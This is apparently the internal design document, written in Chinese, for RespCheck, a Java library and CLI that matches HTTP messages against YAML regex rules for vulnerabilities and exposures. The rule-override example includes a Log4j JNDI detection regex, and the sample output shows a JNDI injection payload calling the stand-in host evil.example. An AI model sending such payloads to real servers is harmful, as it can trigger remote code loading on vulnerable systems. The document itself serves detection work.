# RespCheck 设计文档

语言 Java 8。README 讲怎么用，这份文档记录内部约定。

## 1. 范围

提供：调用方传入请求报文和/或响应报文，返回结构化检测结果；规则用正则写在 YAML 里，改规则不用改代码；内置规则开箱可用，也能传外部规则文件。

不提供：抓包与主动请求、gzip/base64 解码、JSON/XML 结构化解析、漏洞利用生成、版本区间判定。

## 2. 对外 API

入口类只有两个静态扫描方法，外加两个扫描器工厂：

```java
package com.intertraveler.respcheck;

public final class RespCheck {

    private RespCheck() {}

    /** 用内置规则扫描。 */
    public static ScanResult scan(String request, String response) {
        return scan(request, response, null);
    }

    /** 用指定规则扫描；rulesPath 为 null 时只用内置规则。 */
    public static ScanResult scan(String request, String response, String rulesPath);

    /** 构建只含内置规则的扫描器。 */
    public static RespScanner scanner();

    /** 构建扫描器；rulesPath 为 null 时只用内置规则。 */
    public static RespScanner scanner(String rulesPath);
}
```

`request` / `response` 传 `null` 表示不扫这一侧。`rulesPath` 可以是单个 YAML 文件，也可以是目录，目录下所有 `*.yaml` / `*.yml` 合并成一份规则集。

结果用 `result.toJson()` 或 `result.toPrettyJson()` 取 JSON。

除调用方传错类型外，库不抛异常。规则加载失败、正则编译失败、报文不是合法 HTTP，都降级成 `ScanResult.errors` 里的条目。

### 2.1 两种扫描方式的区别

`scan` 每次调用都重新加载规则集（读文件 → 解析 YAML → 合并 → 编译正则），外部规则改完立即生效，代价约 2.7 ms/次。

`scanner` 把加载成本挪到构建时，之后每次只做匹配，约 0.1 ms/次，规则集固定，不支持热更新。

```java
package com.intertraveler.respcheck;

public final class RespScanner {

    public ScanResult scan(String request, String response);
}
```

`RespScanner` 不可变：持有的规则与已编译正则构建后不再变化，扫描的中间状态都在方法局部，因此线程安全，一个实例可以交给多个线程共用。

`RespCheck.scan` 内部走的就是 `RespCheck.scanner(rulesPath).scan(...)`，两条路径只有一份实现，输出结构完全一致；构建期产生的规则错误在 `RespScanner` 的每次扫描结果里原样带出。

固定行为不开放成参数：

| 事项 | 取值 |
|---|---|
| 扫描段 | 4 段全扫，规则级 `targets` 可以再缩小范围 |
| 严重级过滤 | 不过滤，finding 里也不带 `severity` |
| 命中片段 | 每个最长 500 字符，超出截断 |
| 结果排序 | `severity` 降序 → `id` 升序 → `target` 升序 |
| 报文字符集 | 输入统一是 `String`，解码由调用方负责 |
| 规则筛选 | 无，需要裁剪就在外部规则文件里处理 |

### 2.2 命令行入口

`cli/RespCheckCli.java` 提供 `main`，面向脚本与 AI agent 调用。库 API 本身不变，CLI 在其之上做两件事：

1. **gzip 解码**：整份报文是 gzip、或只有 body 是 gzip 时自动解压，解压情况写进输出的 `notes`。库不解码 gzip（见 §9）。
2. **退出码**：`0` 干净、`1` 有命中、`2` 用法或输入错误、`3` 规则集有错（结果不完整）。`3` 优先于 `1`，因为结论不完整比有没有命中更需要先说。

CLI 不回查规则集：库不输出 `severity` / `category`，CLI 也不去查规则定义，严重级只体现在 finding 的排序上（见 §6）。

CLI 里的报文切分（找第一个空行，`\r\n\r\n` 优先于 `\n\n`）与 `MessageParser` 保持一致，保证被解压的正是库会扫的那一段。

其余行为（输入来源、`--rules`）见 README「命令行工具」。

## 3. 数据模型

不可变 final class + final 字段 + JavaBean getter，Jackson 按 getter 序列化，字段名即 JSON 键。Java 8 没有 record，也不引入 Lombok。

```java
public enum Severity {
    CRITICAL, HIGH, MEDIUM, LOW, INFO;

    /** 允许 YAML 写小写形式，如 severity: critical。 */
    @JsonCreator
    public static Severity fromString(String value) {
        return value == null ? null : Severity.valueOf(value.trim().toUpperCase(Locale.ROOT));
    }

    @JsonValue
    public String json() {
        return name().toLowerCase(Locale.ROOT);
    }
}
```

`Rule` 的字段：`id`、`severity`、`category`、`patterns`、`excludes`、`targets`、`tags`、`description`。`severity` 没写时按 `MEDIUM` 处理，`category` 没写时为空。

`Finding` 的字段：`id`、`targets`、`match`、`tags`、`description`。

`ScanResult` 的字段：`findings`、`errors`，另提供 `toJson()` 和 `toPrettyJson()`。

`ScanResult.ScanError` 的字段：`stage`、`source`、`ruleId`、`message`。

- `stage` 只有三种：`rule_load`（文件读不到、YAML 解析不了）、`rule_validate`（规则字段不合法、同层文件之间规则 id 重复）、`rule_compile`（正则编译失败）
- `source` 是内置规则文件名（如 `rules/log4j.yaml`）或外部规则路径
- `ruleId` 无法确定时为 null，序列化时不输出该键

## 4. 报文切分

每份报文切成头部段和体段，四个扫描段：

```
request.headers   request.body   response.headers   response.body
```

切分规则：

1. 以第一个空行为界，优先 `\r\n\r\n`，其次 `\n\n`
2. 空行前是头部段，空行后是体段
3. 没有空行就整份当作体段，不报错
4. 输入是 `String`，字节流由调用方按 UTF-8 解码后传入

## 5. 规则

### 5.1 文件组织

一个文件放一组规则。分两个维度：**产品维度**（针对某个产品的一组规则）与**漏洞类型维度**（与产品无关的通用高危类型）。同一条规则只属于其中一个维度，一个文件只放一个维度，避免两类规则互相拖累，也避免单文件膨胀到无法单独维护。内置规则放在 `rules/` 目录下：

```
rules/
  log4j.yaml          # Apache Log4j2
  shiro.yaml          # Apache Shiro
  apache.yaml         # Apache HTTP Server / Tomcat
  spring.yaml         # Spring / Spring Cloud
  middleware.yaml     # Nacos / Druid / Jenkins / Elasticsearch / H2 / Arthas
  infrastructure.yaml # 容器编排与运维基础设施暴露：Docker / K8s / etcd / Consul ...
  nginx.yaml          # Nginx
  exposure.yaml       # 通用凭据、令牌与错误信息泄露
  fastjson.yaml       # Alibaba Fastjson
  struts2.yaml        # Apache Struts2
  weblogic.yaml       # Oracle WebLogic Server
  app-server.yaml     # JBoss / Jetty / JSF / Solr / GeoServer / OFBiz
  php.yaml            # PHP / PHPUnit
  thinkphp.yaml       # ThinkPHP
  web-framework.yaml  # Django / Rails / Flask
  app-platform.yaml   # Grafana / Confluence / Kibana / Mongo Express 等
  ssrf.yaml           # SSRF：云元数据、协议走私
  injection.yaml      # 注入：命令 / 模板 / 表达式 / 文件包含
  deserialization.yaml # 不安全反序列化
  xxe.yaml            # XML 外部实体注入
  auth.yaml           # 令牌与认证缺陷
  misconfig.yaml      # 安全配置缺陷
  disclosure.yaml     # 敏感信息暴露
```

测试夹具 `test.yaml` 不在内置规则目录里，放在 `src/test/resources/rules/`，只在测试期生效，不进入发布产物。

加载器扫描 classpath 上所有 `/rules` 目录下的 `*.yaml` / `*.yml`，按文件名升序合并。外部规则走同一条路径：给文件就读文件，给目录就合并目录下的 YAML。

### 5.2 字段

| 字段 | 必填 | 说明 |
|---|---|---|
| `id` | 是 | 规则 ID，唯一，同时作为显示名 |
| `patterns` | 是 | 命中正则列表，任一命中即算命中 |
| `description` | 是 | 规则描述，原样出现在输出的 finding 里 |
| `severity` | 否 | `critical` / `high` / `medium` / `low` / `info`，缺省按 `medium` 处理 |
| `category` | 否 | 分类，如 `injection` / `version` / `exposure` / `misconfig`，缺省为空 |
| `excludes` | 否 | 排除正则，默认空 |
| `targets` | 否 | 限定扫描段，默认全部 |
| `tags` | 否 | 任意 `key:value`，默认空 |

未知字段一律忽略，规则文件可以向前兼容。`version` 字段只作注释，不参与逻辑。

`tags` 库不做任何特殊处理，原样透传：

```yaml
tags: ["cve:CVE-2021-44228", "cwe:CWE-917", "product:log4j2", "method:payload"]
```

### 5.3 匹配语义

正向：对每个（扫描段 × 规则），用 `patterns` 逐条匹配该段文本。每次命中产生一条独立 finding。

负向（段级）：规则 `excludes` 中任一正则在这段的任意位置命中，该规则在这段的全部命中都不产出 finding。

排除语义只有段级这一档，没有第二种。

### 5.4 校验

加载时逐条校验，不通过就跳过该条并记一条 error：

1. `id` 必填且非空
2. `description` 必填且非空白
3. `patterns` 非空，元素是非空字符串，单个长度不超过 1000
4. `targets` 元素必须是四个合法段名之一
5. 正则必须能编译
6. ReDoS 启发式：拒绝明显的嵌套量词形态（`(a+)+`、`(.*)*` 等）

`severity` 写了必须是五个枚举值之一，缺省归一为 `medium`。

### 5.5 加载与合并

```
读内置 rules/ 下所有 *.yaml（按文件名升序）
        ↓
rulesPath 非空时读外部文件或目录，读取失败记 error，内置继续
        ↓
按 id 合并，同 id 做字段级合并
        ↓
逐条校验 → 编译正则（patterns + excludes）
        ↓
按 severity 降序、id 升序排列
```

同 id 合并是字段级的：外部规则写了哪些字段就覆盖哪些字段，没写的沿用内置。

三处 id 重复的处理方式各不相同：

| 情况 | 处理 |
|---|---|
| 同一个文件里重复 | 静默合并，后出现的字段覆盖先出现的 |
| 两个外部文件（或两个内置文件）之间重复 | 记一条 `rule_validate` 错误，规则仍按后覆盖前加载 |
| 外部规则覆盖内置规则 | 静默合并，这是对外提供的能力 |

中间那行是刻意加的诊断：规则文件一多（按漏洞类型拆开后有二十多个），拆分时残留的旧副本会让后一个文件静默顶掉前一个文件的字段 —— 规则看起来能加载，却少了一部分 pattern。这类错误很难从现象反推，必须在加载期报出来。

这条链路是 `scan` 每次都要重跑的部分。`RespScanner` 只在构建时跑一次，之后复用 `bind` 的产物（`List<CompiledRule>`），其中每条规则已经持有编译好的 `Pattern`。加载耗时里 YAML 解析占九成以上、正则编译只占百分之几，所以要省就得省掉整条链路，只缓存编译好的正则没有意义。

```yaml
# 内置 RC-JVM-LOG4J-JNDI 的 severity / category / description / tags / targets / excludes 保留，
# 只有 patterns 被替换
- id: RC-JVM-LOG4J-JNDI
  patterns:
    - '\$\{jndi:(?:ldap|ldaps|rmi|dns|java)://[^}\s]+'
```

实现上规则在加载期先以 `Map`（Jackson `JsonNode`）保存，合并后再绑定成 `Rule` 对象，这样字段缺失和字段为空能区分开。合并顺序固定，同样的文件集合总是得到同样的规则集。

### 5.6 同一漏洞的多种检测方法

判据：语义相同就用一条规则多个 `pattern`，语义不同就拆成两条规则，用同一个 `cve:` tag 关联。

原因是一条规则的 `patterns` 共享同一套 `severity` / `category` / `targets` / `excludes`，检测逻辑不同就表达不出来。

| 情形 | 写法 |
|---|---|
| 同一检测点的不同变体（协议名变体、插入空白绕过） | 一条规则，`patterns` 列多条 |
| 不同检测逻辑（载荷特征 / 版本指纹 / 默认密钥） | 两条规则，`id` 加方法后缀，`tags` 里写同一个 `cve:` |

库不按 CVE 聚合，聚合是调用方的策略。

## 6. 输出结构

顶层只有 `findings` 和 `errors` 两个字段：

```json
{
  "findings": [
    {
      "id": "RC-JVM-LOG4J-JNDI",
      "targets": ["request.body"],
      "match": "${jndi:ldap://evil.example/a}",
      "tags": ["cve:CVE-2021-44228", "cve:CVE-2021-45046", "cwe:CWE-917"],
      "description": "检测 ${jndi:...} 查找表达式，命中通常意味着 Log4j2 JNDI 注入可利用"
    }
  ],
  "errors": [
    { "stage": "rule_compile", "source": "/rules/ext.yaml", "ruleId": "RC-BAD", "message": "invalid regex in 'patterns': ..." }
  ]
}
```

finding 的字段：

| 字段 | 类型 | 说明 |
|---|---|---|
| `id` | string | 命中的规则 ID |
| `targets` | string[] | 命中的扫描段，一次命中只涉及一个段 |
| `match` | string | 命中的文本片段，最长 500 字符 |
| `tags` | string[] | 规则 tags，原样透传 |
| `description` | string | 规则描述，原样透传 |

一条 finding 对应一次命中：

- 同一规则在请求体和响应体都命中，两条 finding，`targets` 不同
- 同一规则在同一段命中两处不同内容，两条 finding，`match` 不同
- 同一规则在同一段命中相同内容，去重后一条

去重键 = `id` + `target` + `match`。

其它约定：

- 不输出统计信息，需要分布就自己按 `tags` 聚合
- `severity` / `category` 只存在于规则定义里，不进 finding。`severity` 用于排序，`category` 只是规则作者的分类标记
- 不输出命中偏移和行号，位置由 `match` 片段体现
- 不用固定的 `cve` 字段。漏洞、敏感信息、版本指纹、配置缺陷共用一套字段，具体标识全放 `tags`

## 7. 代码结构与构建

```
RespCheck/
  pom.xml
  README.md
  DESIGN.md
  examples/
    ext-rules.yaml         # 外部规则示例：覆盖内置 + 新增
    internal-rules.yaml    # 外部规则集示例：多条规则 + 多 targets + excludes
  src/main/java/com/intertraveler/respcheck/
    RespCheck.java      # 入口：两个 scan 重载 + 两个 scanner 工厂
    RespScanner.java    # 可复用扫描器：规则集加载一次，不可变、线程安全
    ScanResult.java     # 结果类（含 ScanError）+ toJson / toPrettyJson
    Finding.java        # 单条命中
    Rule.java           # 规则 + Severity 枚举
    RuleLoader.java     # YAML 读取、合并、校验、编译
    MessageParser.java  # 报文切分
    Engine.java         # 匹配引擎：去重、排序
    cli/
      RespCheckCli.java # 命令行入口：main、参数解析、gzip 解码、退出码
  src/main/resources/rules/   # 见 §5.1
  skills/respcheck/          # MCode skill：教 AI 用本工具做渗透测试方向的报文审计
  src/test/java/com/intertraveler/respcheck/
    RespCheckTest.java         # API 与引擎通用行为
    RespCheckBoundaryTest.java # 边界场景：空输入、无分隔符、截断、排序、外部规则
    RespScannerTest.java       # 扫描器：输出一致性、重复扫描稳定性、并发共用、错误暴露、热更新约定
    RuleLoaderTest.java        # 规则加载、合并、校验
    MessageParserTest.java     # 报文切分
    TestSupport.java           # 测试公用工具
    cli/
      RespCheckCliTest.java     # CLI：退出码、JSON 结构、gzip 解码
    <产品>RuleTest.java        # rules/ 下每个 YAML 一个测试类
```

依赖：运行期只有 `jackson-databind` 和 `jackson-dataformat-yaml`，版本由 `jackson-bom` 统一管控，改一处 `jackson.version` 即可，`core` / `annotations` / `databind` 不会漂移。Jackson 2.x 保持 Java 8 基线（字节码 major 52），Jackson 3.x 要求 Java 17，用不了，所以版本不要越过 2.x 末尾。测试期加 JUnit 5。

规则合并用的是 `ObjectNode.properties()`，Jackson 2.19 起才替换已弃用的 `fields()`，所以 Jackson 版本不要低于 2.19。

构建：`mvn -q package`，产物在 `target/` 下，文件名跟 pom 里的版本号走。pom 里用 `<source>1.8</source><target>1.8</target>`，用 JDK 9+ 构建时改成 `<maven.compiler.release>8</maven.compiler.release>` 可以避免 bootclasspath 警告。

## 8. 测试

JUnit 5。

- `RespCheckTest`：API 与引擎通用行为，含 null 与空串、头体切分、段级排除、`targets` 限定、同规则多处命中产出多条 finding、去重、排序、片段截断、JSON 结构、普通流量零误报
- `RespCheckBoundaryTest`：边界场景，含只传一侧报文、没有空行分隔、只有 LF 换行、四个扫描段各命中一次、排除抑制、去重、排序、外部规则集与外部文件缺失
- `RespScannerTest`：扫描器与静态 `scan` 输出逐条一致、同实例重复扫描结果稳定、多线程共用一个实例结果不变、构建期规则错误每次扫描都带得出来、外部规则文件在构建后被修改不生效（热更新约定）
- `RuleLoaderTest`：YAML 解析、同 id 字段级合并、字段校验（`description` 缺失、`severity` 非法）、正则编译失败隔离、ReDoS 拦截、外部路径缺失与 YAML 格式错误降级
- `cli/RespCheckCliTest`：CLI 的退出码约定、JSON 结构、gzip body 解码、外部规则按 id 合并覆盖内置
- `MessageParserTest`：头体切分、无空行、只有头、null 输入、只按第一个空行切分
- `<产品>RuleTest`：`rules/` 下每个产品 YAML 一个测试类，逐条覆盖该文件的规则，并用 `TestSupport` 里的普通业务流量素材做误报回归。`src/test/resources/rules/test.yaml` 没有单独的测试类，它的 `RC-TEST-*` 夹具由上面的通用测试覆盖

## 9. 已知限制

1. `java.util.regex` 没有单次匹配超时，超长报文配病态正则仍可能耗时。靠 §5.4 的启发式拦截兜底，规则文件应来自可信来源
2. 不解码 gzip / chunked / base64，压缩报文基本不会被命中
3. 匹配基于整段文本，不做 JSON/XML 字段级定位，也不输出偏移和行号
4. 不做版本区间判定，版本类规则由正则自行约束
5. 输入是 `String`，字节流解码由调用方负责
6. finding 不带 `severity` / `category`，需要时按 `id` 回查规则文件
